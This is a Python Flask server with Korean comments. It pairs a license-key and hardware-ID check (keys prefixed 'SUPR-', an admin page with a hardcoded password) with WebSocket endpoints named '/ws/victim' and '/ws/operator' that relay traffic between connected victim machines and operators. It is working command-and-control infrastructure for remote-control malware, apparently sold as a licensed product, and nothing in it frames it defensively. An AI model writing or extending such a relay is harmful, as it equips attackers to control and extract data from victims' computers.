from flask import Flask, request, jsonify, render_template_string, send_from_directory
from flask_sock import Sock
import sqlite3
import os
import secrets
import threading

app = Flask(__name__)
sock = Sock(app)
DB_FILE = "licenses.db"
ADMIN_PASS = "adadmin!"

victims = {}
operators = set()

def init_db():
    conn = sqlite3.connect(DB_FILE)
    conn.execute('''
        CREATE TABLE IF NOT EXISTS licenses (
            key TEXT PRIMARY KEY,
            hwid TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    
    # licenses.txt 파일이 있으면 DB에 자동으로 밀어넣기
    if os.path.exists("licenses.txt"):
        with open("licenses.txt", "r", encoding="utf-8") as f:
            for line in f:
                key = line.strip()
                if key:
                    try:
                        conn.execute("INSERT OR IGNORE INTO licenses (key) VALUES (?)", (key,))
                    except:
                        pass
                        
    conn.commit()
    conn.close()

@app.route('/verify', methods=['POST'])
def verify():
    data = request.json
    if not data or 'key' not in data or 'hwid' not in data:
        return jsonify({"valid": False, "msg": "Bad Request"}), 400
    key = data['key'].strip()
    hwid = data['hwid'].strip()
    conn = sqlite3.connect(DB_FILE)
    cur = conn.cursor()
    cur.execute("SELECT hwid FROM licenses WHERE key = ?", (key,))
    row = cur.fetchone()
    if not row:
        conn.close()
        return jsonify({"valid": False, "msg": "Invalid Key"}), 401
    saved_hwid = row[0]
    if saved_hwid is None or saved_hwid == "":
        cur.execute("UPDATE licenses SET hwid = ? WHERE key = ?", (hwid, key))
        conn.commit()
        conn.close()
        return jsonify({"valid": True, "msg": "Registered"}), 200
    elif saved_hwid == hwid:
        conn.close()
        return jsonify({"valid": True, "msg": "OK"}), 200
    else:
        conn.close()
        return jsonify({"valid": False, "msg": "HWID Mismatch"}), 403

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        pw = request.form.get('pw')
        if pw == ADMIN_PASS:
            new_key = f"SUPR-{secrets.token_hex(2).upper()}-{secrets.token_hex(2).upper()}-{secrets.token_hex(2).upper()}"
            conn = sqlite3.connect(DB_FILE)
            try:
                conn.execute("INSERT INTO licenses (key) VALUES (?)", (new_key,))
                conn.commit()
                return f"<h1>생성됨: {new_key}</h1><a href='/admin'>뒤로</a>"
            except sqlite3.IntegrityError:
                return "<h1>키 중복!</h1><a href='/admin'>뒤로</a>"
            finally:
                conn.close()
        else:
            return "<h1>비번 틀림</h1><a href='/admin'>뒤로</a>"
    return '''
    <form method="POST">
        관리자 비번: <input type="password" name="pw">
        <button type="submit">키 생성</button>
    </form>
    '''

@sock.route('/ws/victim')
def ws_victim(ws):
    victim_id = id(ws)
    print(f"[+] Victim connected: {victim_id}")
    victims[victim_id] = ws
    try:
        while True:
            data = ws.receive()
            if data:
                for op in list(operators):
                    try: op.send(data)
                    except: pass
    except Exception as e:
        print(f"[-] Victim disconnected: {victim_id} ({e})")
    finally:
        if victim_id in victims: del victims[victim_id]

@sock.route('/ws/operator')
def ws_operator(ws):
    print("[+] Operator connected")
    operators.add(ws)
    try:
        while True:
            data = ws.receive()
            if data:
                for v in list(victims.values()):
                    try: v.send(data)
                    except: pass
    except Exception as e:
        print(f"[-] Operator disconnected: {e}")
    finally:
        if ws in operators: operators.remove(ws)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=5000)
